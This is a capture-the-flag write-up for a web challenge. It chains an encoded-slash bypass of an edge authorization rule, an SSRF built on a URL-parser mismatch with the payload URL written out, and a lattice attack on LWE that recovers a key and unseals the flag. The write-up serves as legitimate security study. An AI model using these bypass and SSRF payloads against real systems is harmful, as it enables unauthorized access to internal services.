# Clearloom - BackdoorCTF 2026

| Player | Team | Division | Category |
|---|---|---|---|
| zham | 0xZen | Open | Web |

**Flag:** `flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}`

---

## 1. What we got

> Clearloom pools every advertiser's conversions and hands each one back a noised total. One number never leaves: the house benchmark, sealed by the coordinator and logged for the operator console only. The console sits behind the same front door as everything else, and that door is too forgiving. Get the benchmark. The network gets you most of the way. The seal you open yourself.

Web challenge, 471 points, 123 solves, author `s1nn3r`, target `http://136.71.2.216:7000`.

`clearloom-handout.zip` has five files:

```
clearloom/requirements.txt      68 B
clearloom/server.py         15144 B
clearloom/attest_seal.py     1854 B
clearloom/validate.py        1494 B
```

So we get the advertiser API source, the registry URL validator, and the unseal helper. No coordinator source, no static bundle. The description is a map: the console is behind the same front door, the network gets you most of the way, and the seal is the last step.

![recon](assets/01-recon.png)

The SPA bundle (`/assets/index-D-Su3_3f.js`) lists the routes: `/api/v2/register`, `/login`, `/logout`, `/me`, `/campaigns`, `/campaigns/<id>/reports`, `/batches`, `/jobs`, and `/api/v2/operator/attestations/import`. The operator console screen simply POSTs `{}` to that last route and treats a 403 as "restricted".

The site is a small advertiser dashboard. It opens on a sign in / register card, then has Overview, Campaigns, Operator console and Settings. I created a throwaway advertiser account through the register form and landed on the empty overview:

![web login](assets/web-01-login.png)

![web register](assets/web-02-register.png)

![web overview](assets/web-03-overview.png)

---

## 2. The front door: edge rule vs Flask route

The interesting part is a comment in `server.py`, right above the operator handler:

```python
#   Authorization for the operator area is enforced at the edge (path-scoped rule
#   guarding the operator routes); this handler requires an authenticated session.
@app.post("/api/v2/operator/attestations/import")
@require_session
def operator_import():
```

The edge has a path-scoped rule for the operator area, and Flask itself only checks `@require_session`. So the edge is looking at the literal path, while Flask routes on the decoded path. Percent-encoding the slashes should make the two disagree.

In the UI, clicking Operator console as an advertiser shows the gate: the import card is marked `operator-only` and the status is `Unavailable`. That warning comes from the SPA's check POST returning 403.

![web console](assets/web-04-console.png)

The SPA never displays the benchmark or the flag anywhere. The operator console only has that restricted/open status card, no import form and no result view, and the bundle only exists in the coordinator's JSON response. Even there the flag is `sealed_flag` ciphertext, so it only becomes readable after `s` is recovered and `unseal` runs locally.

I registered a normal advertiser account, then tried both spellings:

```
POST /api/v2/operator/attestations/import            -> 403 {"error":"forbidden"}
POST /api/v2/operator%2fattestations%2fimport         -> 400 {"error":"target_not_allowed"}
```

The 403 is the edge rule. The 400 is Flask's `operator_import` running with my advertiser session, validating the URL. The `target_not_allowed` also confirms the allowlist check is reachable.

![bypass](assets/03-bypass.png)

The handler rate limits imports at 30 per minute per user, which is generous enough. It records each job in `import_jobs`, calls `validate_registry_url(url)`, then `fetch_registry(url, payload)`, and relays the result.

---

## 3. Bypass 2: the registry allowlist

`validate.py` is short:

```python
parsed = urlparse(url)
if parsed.scheme not in ("http", "https"):
    return False, "unsupported_scheme"
host = parsed.hostname
if host not in REGISTRY_ALLOWLIST:
    return False, "target_not_allowed"
return True, host

resp = requests.post(url, json=payload, timeout=FETCH_TIMEOUT, allow_redirects=False, ...)
```

The validator parses the URL with `urllib.parse`, but `fetch_registry` hands the raw string to `requests`. Those two do not agree on this URL:

```
http://coord:8002\@registry.clearloom-attest.example/../healthz
```

`urlparse` reads the netloc as `coord:8002\@registry.clearloom-attest.example` and takes everything after the `@` as the hostname, so `parsed.hostname` is `registry.clearloom-attest.example`, which is in the allowlist. `requests` prepares the request as `http://coord:8002/healthz`: it connects to the internal coordinator on port 8002 and sends the POST to `/healthz`. The `..` disappears during URL normalization.

![validate](assets/02-validate.png)

![ssrf](assets/08-ssrf.png)

So the whole internal coordinator is reachable through the import feature. I scanned a few paths with the same trick:

- `/aggregate` returns a noised total and a DP histogram, nothing useful on its own.
- `/healthz` returns 405 `method_not_allowed` on POST, which proves the request landed on the coordinator.
- `/reconcile` returns the interesting one.

---

## 4. The coordinator and the verbose reconcile

`POST /reconcile` with `{}` returns the default `ledger_delta` profile, plus a very helpful `supported_modes` object:

```json
"supported_modes": {
  "profiles": ["ledger_delta", "bucket_rollup", "noised_summary", "dp_histogram"],
  "verbose": {
    "field": "mode",
    "mode": "attestation_verify",
    "note": "attestation verification; emits the registry attestation bundle. Not selectable via reconcile_profile."
  }
}
```

That is the "network gets you most of the way" hint. Trying `reconcile_profile: attestation_verify` gives `unknown reconcile_profile`, and `{"mode":"attestation_verify"}` without a subject gives `subject_required`. With a subject:

```
{"mode": "attestation_verify", "subject": "benchmark"}
```

the coordinator returns `status: attested` and an `attestation_bundle` inside `registry_response.registry_response`. The outer `_audit` block also carries two flag-shaped decoys:

- `benchmark_ref: "flag{not_here_keep_reducing}"`
- `continuation_token: "8ba16aa04c11ba1542b4"`, with a note saying to submit it to `/api/v2/registry/continue`. Doing that returns `{"benchmark":"flag{audit_trail_is_not_the_benchmark}","status":"audit_trail_finalized"}`.

Both are obviously not the benchmark. The real one is `sealed_flag` in the bundle, and the challenge description already told us the seal has to be opened by hand.

![reconcile](assets/04-reconcile.png)

The bundle fields:

```
n = 100, m = 130, q = 1048583, e_bound = 16, scheme = "lwe"
A : 130 x 100 matrix
b : 130 values
sealed_flag : {"ct": 72 hex chars, "tag": 32 hex chars}
```

`subject: "benchmark"` is deterministic across calls, and other subjects produce a different bundle with a different `sealed_flag`. The bundle for `benchmark` is saved as `bundle_raw.json`.

---

## 5. The seal and the LWE instance

`attest_seal.py` tells us exactly what the secret is and how the flag is sealed:

```python
def serialize(s):
    return struct.pack(">H", len(s)) + b"".join(struct.pack("b", x) for x in s)

def _key_nonce(s):
    material = HKDF(algorithm=SHA256(), length=44, salt=None,
                    info=b"clearloom-attest-seal-v1").derive(serialize(s))
    return material[:32], material[32:44]

def unseal(s, ct, tag):
    key, nonce = _key_nonce(s)
    return ChaCha20Poly1305(key).decrypt(nonce, bytes.fromhex(ct) + bytes.fromhex(tag), None)
```

So `s` is a list of `n = 100` integers in `{-1, 0, 1}`, and the bundle is an LWE instance:

```
b_i = <A_i, s> + e_i  (mod q),   |e_i| <= 16,   q = 1048583
```

With `n = 100`, `m = 130` and `q` around 2^20, this is small enough for a lattice attack. Recover `s`, call `unseal`, and the Poly1305 tag either verifies or it does not.

---

## 6. Recovering s with uSVP and BKZ

I used the primal uSVP embedding. For the first `m'` samples, the basis rows are:

```
rows 0..n-1      :  ( scale * e_j , A column j )
rows n..n+m'-1   :  ( 0           , q * e_i    )
row n+m'         :  ( 0           , b          , M )
```

The combination `sum_j s_j * row_j - row_emb` gives `(scale*s, A*s - b, -M) = (scale*s, -e, -M)`, which has norm `sqrt(scale^2 * |s|^2 + |e|^2 + M^2)`. With `scale = 12`, `M = 10`, `m' = 33`, the dimension is `d = 100 + 33 + 1 = 134` and the target norm is `145.3`. The Gaussian heuristic at that dimension is about 553, so the target is well inside the unique-SVP regime. A lattice-estimator check put BKZ-10 (delta about 1.016) in range at `d = 134`.

I first tried all 130 samples with `M = 140`. That gave `d = 231`, target norm 197.8, and much slower reduction. Cutting to 33 samples and using the smaller embedding made the target shorter and the lattice small enough to solve in a few seconds.

![lattice](assets/10-lattice.png)

There is no local gcc, fplll or NTL here, and `fpylll`/`cypari2` had no wheels for this Python, so I wrote the reduction in C++ (`bkz_v2.cpp`) and ran it on tio.run's `cpp-gcc`:

- `__int128` rows and `long double` Gram-Schmidt.
- LLL with delta 0.75, then a pass with delta 0.99.
- BKZ tours with block size `beta = 10`, enumeration capped at 300000 nodes, delta 0.99.
- When a block enumeration finds a shorter combination, `make_unimodular` builds the unimodular transform via extended-GCD completion, applies it to the block, runs local LLL, and refreshes the GSO.
- Each row is checked as a candidate `s`: first `n` coordinates must be divisible by `scale` with quotient in `{-1, 0, 1}`, then the centered residuals against all samples must be at most `e_bound`. Both signs are tested.

A few bugs cost time before the run was clean: the unimodular matrix was not preserving the first row, the GSO swap did not update the stored `bs` vectors, and the checker only tried one sign. After fixing those, the run was:

```
LLL0 done t=0.562485
LLL099 done t=3.36521
tour 1 changed=1 ins=88 minnorm=2302.18 t=3.95288
FOUND tour=2 k=110 maxe=16 ins=156 t=4.32084
S: 1 -1 0 1 1 -1 0 1 0 0 -1 0 1 1 1 0 0 -1 0 -1 0 -1 0 -1 ...
Real time: 6.013 s
```

LLL alone left the shortest row at norm 2302.18. BKZ tour 1 made 88 insertions; early in tour 2, at block `k = 110`, the target row showed up. The `S:` line is the full 100-coordinate secret.

![bkz](assets/11-bkz.png)

![solver](assets/05-lattice.png)

Checking `s` against all 130 samples, not just the 33 used in the lattice, gives a maximum centered residual of 16, exactly the bound:

![lwe](assets/09-lwe.png)

---

## 7. Solve run

The full chain, from the advertiser SPA to the unsealed flag:

![chain](assets/07-chain.png)

`solve.py` does the whole chain: registers a session, sends the encoded operator import with the SSRF URL for `/reconcile` with `{"mode":"attestation_verify","subject":"benchmark"}`, extracts the bundle, builds the 134-dimensional input, sends `bkz_v2.cpp` to tio.run, parses the `S:` line, verifies all 130 residuals, and calls `unseal`.

```console
┌──(zham㉿kali)-[~/BackdoorCTF-2026/clearloom]
└─$ python solve.py
[*] got bundle n=100 m=130 q=1048583 sealed_flag=3c2346261321aac4...
[*] recovered secret (100 coords)
[*] max residual over all 130 samples: 16 (bound 16)
FLAG: flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}
```

![solve](assets/06-solve.png)

---

## 8. Flag

```
flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}
```

Solver: `solve.py`. Helpers: `bkz_v2.cpp` (C++ LLL+BKZ), `run_lwe.py` (builds the lattice input and runs it on TIO), `probe.py` and `live_probe.py` (session, edge bypass, SSRF), `tio_submit.py`, `make_shots.py`, `make_figs.py`. Data: `bundle_raw.json`, `solution.json`, `lwe33_33.txt`, `flag.txt`, and the `*_out.txt` logs. Working notes are in `notes.md`.

---

## 9. Notes / what I learned

- The comment in `server.py` said operator authorization is enforced at the edge, and the Flask handler only had `@require_session`. Percent-encoded slashes route to the same Flask view without matching the edge's literal path rule.
- `urlparse` and `requests` disagree on `http://host:port\@allowlisted/..`: the validator should build the request from the parsed components and pin the host, not pass the raw string to the HTTP client.
- The verbose `supported_modes` hint in `/reconcile` is the intended path; `_audit.benchmark_ref` and the `/api/v2/registry/continue` response are both decoys.
- For this uSVP embedding, dimension and embedding size matter more than raw BKZ strength: 33 samples, `M = 10`, `d = 134` puts the target at norm 145.3 against a 553 Gaussian heuristic, and BKZ-10 finds it in tour 2.
